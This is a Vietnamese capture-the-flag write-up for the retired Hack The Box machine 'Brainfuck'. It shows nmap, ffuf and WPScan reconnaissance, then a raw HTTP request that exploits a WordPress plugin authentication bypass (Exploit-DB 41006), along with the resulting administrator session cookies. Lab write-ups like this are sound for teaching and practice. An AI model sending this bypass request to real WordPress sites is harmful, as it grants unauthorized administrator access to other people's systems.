# Brainfuck

- **Loại:** Machine
- **OS:** Linux
- **Độ khó:** Insane
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap` → `ffuf (sup3rs3cr3t.brainfuck.htb & brainfuck.htb)` → `WPScan (Enumerate plugin & users: admin, administrator)` → `Exploit-DB 41006 (WP Support Plus Responsive Ticket System Auth Bypass via loginGuestFacebook)` → `Session Cookie Administrator`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu:

```bash
sudo nmap -sV -sC -oA nmap 10.129.228.97
```

![step-01](images/step-01.png)

## 1.2 Fuzzing đường dẫn với ffuf

Fuzz các đường dẫn trên hai virtual host `sup3rs3cr3t.brainfuck.htb` và `brainfuck.htb`:

```bash
ffuf -u https://sup3rs3cr3t.brainfuck.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404,500
```

![step-02](images/step-02.png)

```bash
ffuf -u https://brainfuck.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404,500
```

![step-03](images/step-03.png)

Phát hiện trang web chạy **WordPress** → tiếp tục rà quét bằng `wpscan`.

## 1.3 WPScan

Enumerate plugin, theme và danh sách user trên `https://brainfuck.htb`:

```bash
wpscan --url https://brainfuck.htb --disable-tls-checks --no-update \
  --request-timeout 60 --connect-timeout 30 \
  --enumerate p,t,u -v
```

![step-04](images/step-04.png)

![step-05](images/step-05.png)

Hai tài khoản được phát hiện:

```text
admin
administrator
```

![step-06](images/step-06.png)

# 2. Exploit

## 2.1 Khai thác lỗ hổng Plugin WordPress (Exploit-DB 41006)

Tham khảo PoC tại [Exploit-DB 41006](https://www.exploit-db.com/exploits/41006):

![step-07](images/step-07.png)

Gửi request `POST` tới `/wp-admin/admin-ajax.php` với `action=loginGuestFacebook` và `username=administrator` để vượt xác thực và lấy session cookie đăng nhập với quyền `administrator`:

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: brainfuck.htb
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 58

username=administrator&email=sth&action=loginGuestFacebook
```

![step-08](images/step-08.png)

Cookie phiên đăng nhập `administrator` thu được:

```text
administrator|1785314690|iUTL8pQl6wZU1xdZ8ALTSKcNIiDbU9FMYpwBmgLcMWE|7426255f56e49a3433aaf43b7b07a97c0362270c7ba362e3c76ab9a4d3cb94a6 path=/wp-content/plugins

administrator|1785314690|iUTL8pQl6wZU1xdZ8ALTSKcNIiDbU9FMYpwBmgLcMWE|7426255f56e49a3433aaf43b7b07a97c0362270c7ba362e3c76ab9a4d3cb94a6 path=/wp-admin; secure;

administrator|1785314690|iUTL8pQl6wZU1xdZ8ALTSKcNIiDbU9FMYpwBmgLcMWE|fe5d9087ada445916e8ef80e9b3d7b3bc368971bb15c0e6194f943b8c5da76ea path=/; secure; HttpOnly
```
